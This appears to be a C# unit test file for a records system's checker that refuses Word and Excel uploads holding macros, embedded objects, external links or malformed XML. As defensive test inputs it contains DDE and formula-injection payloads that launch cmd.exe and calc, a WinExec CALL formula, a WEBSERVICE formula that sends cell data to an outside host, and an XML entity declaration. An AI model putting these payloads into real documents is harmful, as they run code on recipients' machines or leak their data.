using System.Text;
using Modules.Records.Application.Attachments;
using Modules.Records.Domain.Common;

namespace Modules.Records.Application.Tests.Attachments;

/// <summary>
/// What a Word document or an Excel workbook may hold (roadmap 1.8, D9, PR 2b): the ordinary ones an office writes are
/// taken; macros, controls, embedded files and whatever is taken from outside the file are refused, however the file names
/// them; and one that can be read two ways, or would take unbounded memory to read, is refused as unreadable.
/// </summary>
public sealed class OfficeDocumentCheckTests
{
    private const string ChartType = "application/vnd.openxmlformats-officedocument.drawingml.chart+xml";
    private const string HeaderType = "application/vnd.openxmlformats-officedocument.wordprocessingml.header+xml";
    private static readonly byte[] Png = [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, .. new byte[64]];
    private static readonly byte[] Ole = [0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1, .. new byte[504]];

    // What is taken

    [Fact]
    public async Task A_word_document_is_taken()
    {
        var check = await CheckAsync(OfficeSamples.Word());

        Assert.True(check.IsAccepted, check.Refusal.ToString());
        Assert.Equal((RecordFileKinds.OfficeDocument, OfficeSamples.WordType), (check.Kind, check.ContentType));
        Assert.Equal("docx", RecordFileKinds.DownloadExtension(check.ContentType!));
    }

    [Fact]
    public async Task An_excel_workbook_is_taken()
    {
        var check = await CheckAsync(OfficeSamples.Excel());

        Assert.True(check.IsAccepted, check.Refusal.ToString());
        Assert.Equal((RecordFileKinds.OfficeDocument, OfficeSamples.ExcelType), (check.Kind, check.ContentType));
        Assert.Equal("xlsx", RecordFileKinds.DownloadExtension(check.ContentType!));
    }

    [Fact]
    public async Task What_an_ordinary_document_holds_is_taken()
    {
        // A picture, a header with a page number, a contents list with links to its headings, a link to a web page and one to
        // an e-mail address, a form field, the template it was made from, a printer's settings.
        var document = OfficeSamples.Word(
                OfficeSamples.Field(" TOC \\o \"1-3\" \\h \\z \\u ") + OfficeSamples.Field(" HYPERLINK \\l \"_Toc1\" \\o \"Go to it\" ")
                + OfficeSamples.Field(" HYPERLINK \"https://example.com/a?b=c\" \\t \"_blank\" ") + OfficeSamples.Field(" MERGEFIELD Name ")
                + OfficeSamples.Field(" =2+2 ") + OfficeSamples.Field(" MACROBUTTON NoMacro [Click here and type] ")
                + "<w:p><w:fldSimple w:instr=\" DATE \\@ &quot;d MMMM yyyy&quot; \"><w:r><w:t>1 May 2026</w:t></w:r></w:fldSimple></w:p>"
                + "<w:p><w:r><w:t>He said the words INCLUDEPICTURE and DDEAUTO | to me.</w:t></w:r></w:p>")
            .Default("png", "image/png")
            .Data("word/media/image1.png", Png)
            .Relationship("image", "media/image1.png")
            .Relationship("hyperlink", "https://example.com/", isExternal: true)
            .Relationship("hyperlink", "mailto:records@example.com", isExternal: true)
            .Relationship("hyperlink", "tel:+15555550100", isExternal: true)
            .Part("word/header1.xml", $"<w:hdr {OfficeSamples.WordNamespaces}>{OfficeSamples.Field(" PAGE ")}</w:hdr>", HeaderType)
            .Relationship("header", "header1.xml")
            .Part("word/settings.xml", $"<w:settings {OfficeSamples.WordNamespaces}/>",
                "application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml")
            .Relationship("settings", "settings.xml")
            .Relationship("attachedTemplate", @"file:///C:\Users\jdoe\Templates\Report.dotx", isExternal: true, from: "word/settings.xml")
            .Data("word/printerSettings1.bin", [1, 2, 3, 4], "application/vnd.openxmlformats-officedocument.wordprocessingml.printerSettings");

        var check = await CheckAsync(document);

        Assert.True(check.IsAccepted, check.Refusal.ToString());
    }

    [Theory]
    [InlineData("VLOOKUP(A1,Table1[[#This Row],[In | out]],2,FALSE)")]
    [InlineData("'Property room'!A1&\" | \"&\"c:\\temp\"")]
    [InlineData("HYPERLINK(\"https://example.com\",\"Site\")")]
    [InlineData("'O''Brien'!B2")]
    [InlineData("IMAGES(1)+MYCALL(2)")]
    public async Task An_ordinary_formula_is_taken(string formula) =>
        Assert.True((await CheckAsync(OfficeSamples.Excel(Cell(formula)))).IsAccepted);

    [Fact]
    public async Task A_file_streamed_as_it_was_written_is_taken()
    {
        // LibreOffice and many libraries write an entry's sizes after its data.
        foreach (var (signed, isLong) in new[] { (true, false), (false, false), (true, true), (false, true) })
        {
            var bytes = OfficeSamples.Word().Package(e => e with { Flags = 0x0008, HasDescriptorSignature = signed, HasLongDescriptor = isLong }).Build();

            Assert.True((await CheckAsync(bytes)).IsAccepted, $"signed {signed}, long {isLong}");
        }
    }

    // What the file is

    [Theory]
    [InlineData(OfficeSamples.WordType + ".main+xml", RecordFileRefusal.None)]
    [InlineData("application/vnd.ms-word.document.macroEnabled.main+xml", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("application/vnd.ms-word.template.macroEnabledTemplate.main+xml", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("application/vnd.openxmlformats-officedocument.wordprocessingml.template.main+xml", RecordFileRefusal.NotARecordFile)]
    [InlineData("application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml", RecordFileRefusal.NotARecordFile)]
    [InlineData("application/vnd.ms-powerpoint.presentation.macroEnabled.main+xml", RecordFileRefusal.NotARecordFile)]
    [InlineData("application/xml", RecordFileRefusal.NotARecordFile)]
    public async Task The_main_parts_type_says_what_the_file_is(string mainType, RecordFileRefusal refusal) =>
        Assert.Equal(refusal, (await CheckAsync(OfficeSamples.Word(mainType: mainType))).Refusal);

    [Fact]
    public async Task A_macro_workbook_is_active() =>
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Excel(mainType: "application/vnd.ms-excel.sheet.macroEnabled.main+xml"));

    [Theory]
    // An older Office file, and a newer one with a password, which is wrapped in one.
    [InlineData(512)]
    [InlineData(8)]
    public async Task An_older_or_protected_office_file_is_told_what_to_do(int length)
    {
        var check = await CheckAsync(Ole[..length]);

        Assert.Equal((RecordFileRefusal.OfficeOldFormat, RecordFileKinds.OfficeDocument), (check.Refusal, check.Kind));
    }

    [Fact]
    public async Task An_archive_is_no_record_file()
    {
        var archive = await CheckAsync(new ZipSamples().Entry("photo.txt", "Statement").Build());
        // Named like an office file, but without what every one has.
        var named = await CheckAsync(new ZipSamples().Entry("word/document.xml", "<a/>").Build());

        Assert.Equal((RecordFileRefusal.NotARecordFile, (string?)null), (archive.Refusal, archive.Kind));
        Assert.Equal((RecordFileRefusal.NotARecordFile, (string?)null), (named.Refusal, named.Kind));
    }

    // Macros, controls, embedded files

    [Theory]
    [InlineData("word/vbaProject.bin", "application/vnd.ms-office.vbaProject")]
    [InlineData("word/VBAPROJECT.BIN", "image/png")]
    [InlineData("word/other.bin", "application/vnd.ms-office.vbaProject")]
    [InlineData("word/embeddings/oleObject1.bin", "application/vnd.openxmlformats-officedocument.oleObject")]
    [InlineData("word/embeddings/image1.png", "image/png")]
    [InlineData("word/embeddings/Microsoft_Excel_Sheet1.xlsx", OfficeSamples.ExcelType)]
    [InlineData("word/activeX/activeX1.bin", "application/vnd.ms-office.activeX")]
    [InlineData("word/a.bin", "application/octet-stream")]
    [InlineData("word/afchunk.mht", "message/rfc822")]
    [InlineData("word/afchunk.html", "text/html")]
    [InlineData("word/afchunk.rtf", "application/rtf")]
    [InlineData("word/a.js", "application/javascript")]
    public async Task A_part_that_is_neither_xml_nor_a_picture_font_or_setting_is_active(string name, string type) =>
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word().Data(name, [1, 2, 3, 4, 5, 6, 7, 8], type));

    [Theory]
    [InlineData("image/png")]
    [InlineData("application/vnd.openxmlformats-officedocument.obfuscatedFont")]
    [InlineData("application/vnd.openxmlformats-officedocument.wordprocessingml.printerSettings")]
    public async Task An_embedded_file_called_something_else_is_active(string type)
    {
        foreach (var data in new[] { Ole, "PK\x03\x04 and the rest"u8.ToArray(), "%PDF-1.7 and the rest"u8.ToArray(), "{\\rtf1 and the rest}"u8.ToArray() })
            await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word().Data("word/media/image1.bin", data, type));
    }

    [Fact]
    public async Task Xml_that_says_it_is_a_picture_or_a_font_is_unreadable()
    {
        // Some programs find a header by its relationship alone, and would read the field in it.
        var header = $"<w:hdr {OfficeSamples.WordNamespaces}>{OfficeSamples.Field(" INCLUDETEXT \"https://example.com/a\" ")}</w:hdr>";
        foreach (var type in new[] { "image/png", "application/x-fontdata", "application/vnd.openxmlformats-officedocument.obfuscatedFont" })
            foreach (var data in new byte[][]
                     {
                         Encoding.UTF8.GetBytes(header),
                         [0xEF, 0xBB, 0xBF, .. Encoding.UTF8.GetBytes(header)],
                         Encoding.UTF8.GetBytes("<!--\u007F\u00E9-->\r\n" + header),
                         Encoding.UTF8.GetBytes(new string('\n', 100_000) + header),
                         [0xFF, 0xFE, .. Encoding.Unicode.GetBytes(header)],
                         Encoding.BigEndianUnicode.GetBytes(header),
                     })
                await RefusedAsync(RecordFileRefusal.OfficeUnreadable,
                    OfficeSamples.Word().Data("word/header1.xml", data, type).Relationship("header", "header1.xml"));
        // A font's first bytes are scrambled, and may be a "<" among others that no XML holds.
        byte[] font = [(byte)'<', 0x01, 0xB2, 0x00, .. new byte[100]];
        Assert.True((await CheckAsync(OfficeSamples.Word().Data("word/fonts/font1.odttf", font,
            "application/vnd.openxmlformats-officedocument.obfuscatedFont").Relationship("font", "fonts/font1.odttf"))).IsAccepted);
    }

    [Theory]
    [InlineData("<w:p><w:altChunk r:id=\"rId2\" xmlns:r=\"r\"/></w:p>")]
    [InlineData("<w:p><w:r><w:object><w:control r:id=\"rId2\" xmlns:r=\"r\"/></w:object></w:r></w:p>")]
    [InlineData("<w:p><w:r><w:object><o:OLEObject xmlns:o=\"urn:schemas-microsoft-com:office:office\" Type=\"Link\" ProgID=\"Package\"/></w:object></w:r></w:p>")]
    public async Task An_embedded_file_reached_by_a_relationship_of_another_type_is_active(string body) =>
        // Its relationship says it is a picture, and so does its content type.
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word(body)
            .Data("word/media/image1.png", "MIME-Version: 1.0"u8.ToArray(), "image/png").Relationship("image", "media/image1.png"));

    [Theory]
    [InlineData("<path d=\"M0 0\"/><use xlink:href=\"#a\"/><image href=\"data:image/png;base64,AAAA\"/><a href=\"https://example.com/\"/>", RecordFileRefusal.None)]
    [InlineData("<image xlink:href=\"https://example.com/pixel.png\"/>", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("<image href=\"\\\\server\\share\\a.png\"/>", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("<a href=\"file://server/share\"/>", RecordFileRefusal.OfficeOutsideContent)]
    public async Task An_svg_picture_that_draws_from_outside_is_refused(string drawing, RecordFileRefusal refusal)
    {
        var check = await CheckAsync(OfficeSamples.Word().Relationship("image", "media/image1.svg").Part("word/media/image1.svg",
            $"<svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\">{drawing}</svg>", "image/svg+xml"));

        Assert.Equal(refusal, check.Refusal);
    }

    [Theory]
    [InlineData("http://schemas.microsoft.com/office/2006/relationships/vbaProject")]
    [InlineData("http://schemas.microsoft.com/office/2006/relationships/keyMapCustomizations")]
    [InlineData("http://schemas.microsoft.com/office/2011/relationships/webextensiontaskpanes")]
    [InlineData("http://schemas.microsoft.com/office/2006/relationships/ui/extensibility")]
    [InlineData("oleObject")]
    [InlineData("OLEOBJECT")]
    [InlineData("package")]
    [InlineData("aFChunk")]
    [InlineData("control")]
    // The other edition of the standard has other addresses.
    [InlineData("http://purl.oclc.org/ooxml/officeDocument/relationships/oleObject")]
    public async Task A_relationship_to_active_content_is_refused_by_its_type(string type)
    {
        // What it leads to is harmless by its name and its content type.
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word().Part("word/a.xml", "<a/>").Relationship(type, "a.xml"));
        // And from any part, not only the main one.
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent,
            OfficeSamples.Word().Part("word/header1.xml", $"<w:hdr {OfficeSamples.WordNamespaces}/>", HeaderType).Relationship(type, "a.xml", from: "word/header1.xml"));
    }

    [Theory]
    [InlineData("xlMacrosheet", "application/vnd.ms-excel.macrosheet+xml")]
    [InlineData("dialogsheet", "application/vnd.openxmlformats-officedocument.spreadsheetml.dialogsheet+xml")]
    public async Task A_workbooks_macro_sheet_is_active(string relationship, string type)
    {
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Excel().Part("xl/sheets/a.xml", "<a/>", type));
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Excel().Part("xl/sheets/a.xml", "<a/>").Relationship(relationship, "sheets/a.xml"));
    }

    [Theory]
    [InlineData("<xdr:sp macro=\"[1]!Run\" xmlns:xdr=\"x\"/>")]
    [InlineData("<xdr:sp macro=\"cmd|' /c calc'!A0\" xmlns:xdr=\"x\"/>")]
    [InlineData("<x:FmlaMacro xmlns:x=\"urn:schemas-microsoft-com:office:excel\">[1]!Run</x:FmlaMacro>")]
    public async Task A_drawing_that_runs_another_workbooks_macro_is_active(string drawing) =>
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Excel().Part("xl/drawings/drawing1.xml", $"<d>{drawing}</d>"));

    [Fact]
    public async Task An_online_videos_player_is_active() =>
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word(
            "<w:p><wp15:webVideoPr xmlns:wp15=\"http://schemas.microsoft.com/office/word/2012/wordprocessingDrawing\" embeddedHtml=\"&lt;iframe/&gt;\"/></w:p>"));

    // What comes from outside

    [Theory]
    [InlineData("image", "https://example.com/pixel.png")]
    [InlineData("image", @"file://\\server\share\a.png")]
    [InlineData("attachedTemplate", "https://example.com/a.dotm")]
    [InlineData("attachedTemplate", @"\\server\share\a.dotm")]
    [InlineData("attachedTemplate", @"file:///\\server\share\a.dotm")]
    [InlineData("attachedTemplate", "file://server/share/a.dotm")]
    [InlineData("hyperlink", @"file:///\\server\share\a.docx")]
    [InlineData("hyperlink", "a.docx")]
    [InlineData("hyperlink", "ms-word:ofe|u|https://example.com/a.docm")]
    [InlineData("hyperlink", "javascript:alert(1)")]
    [InlineData("subDocument", "chapter.docx")]
    [InlineData("frame", "https://example.com/")]
    [InlineData("externalLinkPath", "Book2.xlsx")]
    [InlineData("mailMergeSource", @"file:///C:\people.xlsx")]
    [InlineData("anythingNew", "https://example.com/")]
    public async Task A_relationship_that_leads_outside_is_refused_unless_a_person_clicks_it(string type, string target)
    {
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent, OfficeSamples.Word().Relationship(type, target, isExternal: true));
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent, OfficeSamples.Excel().Relationship(type, target, isExternal: true));
    }

    [Theory]
    [InlineData("oleObject", "https://example.com/a.hta")]
    [InlineData("aFChunk", "https://example.com/a.html")]
    public async Task An_object_or_file_from_outside_is_active(string type, string target) =>
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word().Relationship(type, target, isExternal: true));

    [Theory]
    [InlineData("https://example.com/a.png")]
    [InlineData("//example.com/a.png")]
    [InlineData(@"\\server\share\a.png")]
    public async Task An_outside_address_in_a_relationship_that_says_it_is_inside_is_refused(string target) =>
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent, OfficeSamples.Word().Relationship("image", target));

    [Theory]
    [InlineData("externalLink", "application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml")]
    [InlineData("connections", "application/vnd.openxmlformats-officedocument.spreadsheetml.connections+xml")]
    [InlineData("queryTable", "application/vnd.openxmlformats-officedocument.spreadsheetml.queryTable+xml")]
    [InlineData("volatileDependencies", "application/vnd.openxmlformats-officedocument.spreadsheetml.volatileDependencies+xml")]
    public async Task A_workbooks_link_or_data_connection_is_refused(string relationship, string type)
    {
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent, OfficeSamples.Excel().Part("xl/other/a.xml", "<a/>", type));
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent, OfficeSamples.Excel().Part("xl/other/a.xml", "<a/>").Relationship(relationship, "other/a.xml"));
    }

    [Theory]
    [InlineData("<v:imagedata src=\"https://example.com/a.png\"/>")]
    [InlineData("<v:shape href=\"\\\\server\\share\\a.docx\"/>")]
    public async Task An_older_drawing_that_names_its_picture_by_address_is_refused(string drawing) =>
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent, OfficeSamples.Word($"<w:p><w:r><w:pict>{drawing}</w:pict></w:r></w:p>"));

    [Theory]
    [InlineData("<w:mailMerge><w:connectString w:val=\"Provider=Microsoft.ACE.OLEDB.12.0\"/></w:mailMerge>")]
    [InlineData("<w:mailMerge><w:query w:val=\"SELECT * FROM a\"/></w:mailMerge>")]
    [InlineData("<w:mailMerge><w:dataSource/></w:mailMerge>")]
    public async Task A_mail_merges_source_is_refused(string settings) =>
        await RefusedAsync(RecordFileRefusal.OfficeOutsideContent,
            OfficeSamples.Word().Part("word/settings.xml", $"<w:settings {OfficeSamples.WordNamespaces}>{settings}</w:settings>"));

    // Word's fields

    [Theory]
    [InlineData("DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc.exe\"", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("  dde excel book1 ", RecordFileRefusal.OfficeActiveContent)]
    [InlineData(" EMBED Package ", RecordFileRefusal.OfficeActiveContent)]
    [InlineData(" CONTROL Forms.TextBox.1 ", RecordFileRefusal.OfficeActiveContent)]
    [InlineData(" PRINT \"%!PS\" ", RecordFileRefusal.OfficeActiveContent)]
    [InlineData(" INCLUDEPICTURE \"https://example.com/a.png\" \\d ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" INCLUDETEXT \"\\\\\\\\server\\\\share\\\\a.docx\" ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" LINK Excel.Sheet.8 \"c:\\\\a.xls\" ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" DATABASE \\d \"c:\\\\a.mdb\" ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" RD \"c:\\\\chapter.docx\" ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" HYPERLINK \"\\\\\\\\server\\\\share\" ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" HYPERLINK \\o \"https://example.com\" \"file:///c:/a.exe\" ", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData(" HYPERLINK \\\\server\\share ", RecordFileRefusal.OfficeOutsideContent)]
    public async Task A_field_that_runs_or_fetches_is_refused_wherever_it_is(string instruction, RecordFileRefusal refusal)
    {
        var field = OfficeSamples.Field(instruction);
        await RefusedAsync(refusal, OfficeSamples.Word(field));
        await RefusedAsync(refusal, OfficeSamples.Word().Part("word/header1.xml", $"<w:hdr {OfficeSamples.WordNamespaces}>{field}</w:hdr>", HeaderType));
        await RefusedAsync(refusal, OfficeSamples.Word($"<w:p><w:fldSimple w:instr=\"{OfficeSamples.Xml(instruction)}\"/></w:p>"));
        // Inside another field's result, and inside its instruction.
        await RefusedAsync(refusal, OfficeSamples.Word(OfficeSamples.Field(" PAGE ").Replace("<w:r><w:t>result</w:t></w:r>", field)));
        await RefusedAsync(refusal, OfficeSamples.Word(OfficeSamples.Field(" IF ").Replace("<w:r><w:fldChar w:fldCharType=\"separate\"/></w:r>", field)));
        // In a text box, and in an alternative Word may read.
        await RefusedAsync(refusal, OfficeSamples.Word($"<w:p><w:r><mc:AlternateContent><mc:Choice Requires=\"wps\"><wps:txbx><w:txbxContent>{field}</w:txbxContent></wps:txbx></mc:Choice></mc:AlternateContent></w:r></w:p>"));
        // Deleted with changes tracked: one click brings it back.
        await RefusedAsync(refusal, OfficeSamples.Word(field.Replace("instrText", "delInstrText")));
        // With no field open and none closed.
        await RefusedAsync(refusal, OfficeSamples.Word(field.Replace("<w:r><w:fldChar w:fldCharType=\"end\"/></w:r>", "")));
        await RefusedAsync(refusal, OfficeSamples.Word($"<w:p><w:r><w:instrText>{OfficeSamples.Xml(instruction)}</w:instrText></w:r></w:p>"));
    }

    [Theory]
    [InlineData("<w:r><w:instrText>DD</w:instrText></w:r><w:r><w:rPr><w:b/></w:rPr><w:instrText>EAUTO c:\\\\cmd.exe</w:instrText></w:r>")]
    [InlineData("<w:r><w:instrText>D</w:instrText><w:instrText>DE</w:instrText></w:r><w:proofErr w:type=\"spellStart\"/><w:ins w:id=\"1\"><w:r><w:instrText>AUTO c</w:instrText></w:r></w:ins>")]
    public async Task A_field_type_split_over_runs_is_joined(string runs) =>
        await RefusedAsync(RecordFileRefusal.OfficeActiveContent, OfficeSamples.Word(FieldOf(runs)));

    [Theory]
    // The type comes from another field's result (QUOTE spells it in character codes).
    [InlineData("<w:r><w:fldChar w:fldCharType=\"begin\"/></w:r><w:r><w:instrText> QUOTE 68 68 69 </w:instrText></w:r><w:r><w:fldChar w:fldCharType=\"end\"/></w:r><w:r><w:instrText> c</w:instrText></w:r>")]
    [InlineData("<w:fldSimple w:instr=\" QUOTE 68 68 69 \"/><w:r><w:instrText> c</w:instrText></w:r>")]
    // Half of it is somewhere Word may not read, or of a sort it may not join.
    [InlineData("<w:r><w:instrText>DD</w:instrText><mc:AlternateContent/><w:instrText>E c</w:instrText></w:r>")]
    [InlineData("<w:r><w:instrText>DD</w:instrText><w:drawing/><w:instrText>E c</w:instrText></w:r>")]
    [InlineData("<w:r><w:instrText>DD</w:instrText><w:t>E c</w:t></w:r>")]
    [InlineData("<w:r><w:instrText>DD</w:instrText><w:delInstrText>E c</w:delInstrText></w:r>")]
    [InlineData("<w:r><w:instrText>DD&#x200B;E c</w:instrText></w:r>")]
    [InlineData("<w:r><w:instrText>DD&#xAD;E c</w:instrText></w:r>")]
    public async Task A_field_whose_type_is_not_plainly_written_is_unreadable(string runs) =>
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word(FieldOf(runs)));

    [Theory]
    // Word reads one of the two, so a field that starts in one and goes on after it is read two ways.
    [InlineData("<mc:AlternateContent><mc:Choice Requires=\"wps\"><w:r><w:fldChar w:fldCharType=\"begin\"/></w:r></mc:Choice></mc:AlternateContent><w:r><w:instrText> PAGE </w:instrText></w:r>")]
    [InlineData("<w:r><w:fldChar w:fldCharType=\"begin\"/><w:instrText> PAGE </w:instrText><mc:AlternateContent><mc:Fallback><w:fldChar w:fldCharType=\"separate\"/></mc:Fallback></mc:AlternateContent></w:r>")]
    [InlineData("<w:r><w:rPr><w:fldChar w:fldCharType=\"begin\"/></w:rPr></w:r>")]
    [InlineData("<w:r><w:fldChar w:fldCharType=\"start\"/></w:r>")]
    public async Task A_field_that_can_be_read_two_ways_is_unreadable(string runs) =>
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word($"<w:p>{runs}</w:p>"));

    // Excel's formulas

    [Theory]
    [InlineData("cmd|'/c calc'!A0", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("1+cmd|'/c calc'!A0", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("\"a\"&MSEXCEL|'\\..\\cmd.exe /c calc'!A0", RecordFileRefusal.OfficeActiveContent)]
    [InlineData("'\\\\server\\share\\[Book.xlsx]Sheet1'!A1", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("'https://example.com/[Book.xlsx]Sheet1'!A1", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("_xlfn.WEBSERVICE(\"https://example.com/?\"&A1)", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("_xlfn.IMAGE(\"https://example.com/a.png\")", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("webservice (A1)", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("RTD(\"a.b\",,\"c\")", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("CALL(\"Kernel32\",\"WinExec\",\"JCJ\",\"calc\",0)", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("REGISTER.ID(\"a\",\"b\")", RecordFileRefusal.OfficeOutsideContent)]
    [InlineData("\"never closed", RecordFileRefusal.OfficeUnreadable)]
    [InlineData("Table1[never closed", RecordFileRefusal.OfficeUnreadable)]
    public async Task A_formula_that_runs_or_fetches_is_refused_wherever_it_is(string formula, RecordFileRefusal refusal)
    {
        await RefusedAsync(refusal, OfficeSamples.Excel(Cell(formula)));
        await RefusedAsync(refusal, OfficeSamples.Excel(workbook: $"<definedNames><definedName name=\"a\">{OfficeSamples.Xml(formula)}</definedName></definedNames>"));
        await RefusedAsync(refusal, OfficeSamples.Excel().Part("xl/charts/chart1.xml", $"<c:chart xmlns:c=\"c\"><c:f>{OfficeSamples.Xml(formula)}</c:f></c:chart>", ChartType));
        await RefusedAsync(refusal, OfficeSamples.Excel().Part("xl/worksheets/sheet2.xml",
            $"<worksheet xmlns=\"{OfficeSamples.ExcelNamespace}\"><conditionalFormatting><cfRule><formula>{OfficeSamples.Xml(formula)}</formula></cfRule></conditionalFormatting></worksheet>"));
        // Split by a comment and a CDATA section, as XML lets text be.
        await RefusedAsync(refusal, OfficeSamples.Excel($"<row><c><f>{OfficeSamples.Xml(formula[..3])}<!-- a --><![CDATA[{formula[3..]}]]></f></c></row>"));
    }

    // One reading only

    [Theory]
    [InlineData("<!DOCTYPE a [<!ENTITY b \"c\">]><a>&b;</a>")]
    [InlineData("<!DOCTYPE a SYSTEM \"https://example.com/a.dtd\"><a/>")]
    [InlineData("<?xml version=\"1.0\" encoding=\"utf-7\"?><a/>")]
    [InlineData("<?xml version=\"1.0\" encoding=\"windows-1252\"?><a/>")]
    [InlineData("<a><b></a>")]
    [InlineData("<a/><b/>")]
    [InlineData("not XML")]
    public async Task A_part_that_is_not_plain_well_formed_xml_in_utf8_is_unreadable(string xml) =>
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word().Data("word/a.xml", Encoding.UTF8.GetBytes(xml)));

    [Fact]
    public async Task A_part_in_utf16_or_broken_utf8_is_unreadable()
    {
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word().Data("word/a.xml", [0xFF, 0xFE, .. Encoding.Unicode.GetBytes("<a/>")]));
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word().Data("word/a.xml", [.. "<a>"u8, 0xC3, .. "</a>"u8]));
    }

    [Fact]
    public async Task A_part_with_no_content_type_is_unreadable() =>
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word().Data("word/a.unknown", [1, 2, 3]));

    [Theory]
    [InlineData("<Override PartName=\"/word/document.xml\" ContentType=\"application/xml\"/>")]
    [InlineData("<Default Extension=\"XML\" ContentType=\"text/plain\"/>")]
    [InlineData("<Other/>")]
    [InlineData("<a xmlns=\"b\"/>")]
    [InlineData("text")]
    [InlineData("<Default Extension=\"a\"/>")]
    public async Task A_content_type_list_with_two_answers_is_unreadable(string more) =>
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, Changed(OfficeSamples.Word(), "[Content_Types].xml", "</Types>", more + "</Types>"));

    [Fact]
    public async Task Relationships_with_two_main_parts_or_none_that_exists_are_not_read()
    {
        const string end = "</Relationships>";
        const string main = "<Relationship Id=\"a\" Type=\"http://purl.oclc.org/ooxml/officeDocument/relationships/officeDocument\" Target=\"word/other.xml\"/>";
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, Changed(OfficeSamples.Word(), "_rels/.rels", end, main + end));
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, Changed(OfficeSamples.Word(), "_rels/.rels", "word/document.xml", "word/other.xml"));
    }

    // Bounded memory

    [Fact]
    public async Task Xml_that_would_take_unbounded_memory_is_unreadable()
    {
        // One tag of 3 MB, 1,100 elements deep, and 40,000 different names. Each part is kept large enough by a picture that
        // does not compress that the archive's own limit is not what refuses it.
        var picture = Noise(200 * 1024);
        foreach (var xml in new[]
                 {
                     $"<a b=\"{new string('c', 3 * 1024 * 1024)}\"/>",
                     string.Concat(Enumerable.Repeat("<a>", 1_100)) + string.Concat(Enumerable.Repeat("</a>", 1_100)),
                     $"<a>{string.Concat(Enumerable.Range(0, 40_000).Select(i => $"<b{i}/>"))}</a>",
                 })
            await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word().Data("word/media/a.png", picture, "image/png").Part("word/a.xml", xml));
    }

    [Fact]
    public async Task Long_text_and_many_elements_are_only_read()
    {
        // 3 MB of text in one element, and 100,000 elements of one name: neither is held.
        var document = OfficeSamples.Word($"<w:p><w:r><w:t>{new string('a', 3 * 1024 * 1024)}</w:t></w:r></w:p>{string.Concat(Enumerable.Repeat("<w:p/>", 100_000))}")
            .Data("word/media/a.png", Noise(200 * 1024), "image/png");

        Assert.True((await CheckAsync(document)).IsAccepted);
    }

    [Fact]
    public async Task Fields_nested_past_what_word_opens_are_unreadable()
    {
        const string open = "<w:r><w:fldChar w:fldCharType=\"begin\"/><w:instrText>IF </w:instrText></w:r>";
        await RefusedAsync(RecordFileRefusal.OfficeUnreadable, OfficeSamples.Word($"<w:p>{string.Concat(Enumerable.Repeat(open, 101))}</w:p>"));
    }

    private static string Cell(string formula) => $"<row r=\"1\"><c r=\"A1\"><f>{OfficeSamples.Xml(formula)}</f><v>0</v></c></row>";

    private static string FieldOf(string runs) =>
        $"<w:p><w:r><w:fldChar w:fldCharType=\"begin\"/></w:r>{runs}<w:r><w:fldChar w:fldCharType=\"end\"/></w:r></w:p>";

    /// <summary>The document with one part's text changed, written again whole.</summary>
    private static byte[] Changed(OfficeSamples document, string part, string text, string replacement) =>
        document.Package(e => e.Name != part
            ? e
            : e with { Data = Encoding.UTF8.GetBytes(Encoding.UTF8.GetString(e.Data).Replace(text, replacement, StringComparison.Ordinal)) }).Build();

